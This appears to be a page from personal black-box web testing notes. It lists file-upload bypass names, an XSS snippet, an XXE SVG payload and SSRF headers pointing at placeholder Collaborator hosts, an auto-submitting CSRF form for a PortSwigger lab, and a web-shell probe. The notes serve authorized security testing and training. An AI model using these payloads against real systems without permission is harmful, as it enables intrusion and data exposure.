[Home](../README.md) / [Black box testing](README.md)

# 6. Payloads and test cases

> **In plain words:** Ready-to-use tests for uploads, XXE, CSRF and SSRF.

**On this page:** [File upload test cases](#file-upload-test-cases) · [Small payloads](#small-payloads) · [XXE in an SVG image](#xxe-in-an-svg-image) · [CSRF](#csrf) · [SSRF](#ssrf) · [Session replay](#session-replay)

## File upload test cases

| Test | Example |
|---|---|
| Double extension | `shell.php.jpg` |
| Null byte | `shell.php%00.jpg` |
| Content does not match the type | Rename a PHP file to `.jpg` |
| Other PHP extensions | `.php5`, `.php7`, `.phtml` |
| Changed content type | `Content-Type: image/jpeg` |
| HTML content | `text/html` with `.asp`, `.aspx` or `.php` |
| XML parsing | `text/xml` or `image/svg+xml` |

If you find `.asp` pages in an authorized test, check for a web shell someone may have left, such as `cmd.asp?exec=whoami`.

## Small payloads

```html
<a href="#" onclick="alert('XSS')">Click me</a>
```

`%2e%2e%2f` is the URL-encoded form of `../`.

## XXE in an SVG image

Upload this file. A request in Collaborator confirms the flaw:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
<!ENTITY xxe SYSTEM "http://YOUR-COLLABORATOR/xxe-test">
]>
<svg xmlns="http://www.w3.org/2000/svg" version="1.1">
<text font-size="14" x="10" y="20">&xxe;</text>
</svg>
```

## CSRF

```html
<form method="POST" action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email">
  <input type="hidden" name="email" value="anything@web-security-academy.net">
</form>
<script>document.forms[0].submit();</script>
```

More: [CSRF](../owasp/13-csrf.md).

## SSRF

Send your Collaborator address in a parameter and in headers, then look for incoming requests:

```http
GET /fetch?url=http://YOUR-COLLABORATOR HTTP/1.1
X-Forwarded-Host: YOUR-COLLABORATOR
X-Forwarded-For: YOUR-COLLABORATOR
Referer: http://YOUR-COLLABORATOR
```

## Session replay

*My notes have only the heading.* The idea is to send a captured request or session cookie again and check whether it still works after logout.

---

Previous: [5. Common findings and severity](05-common-findings.md) | Next: [7. Practice: Google Gruyere](07-google-gruyere.md)
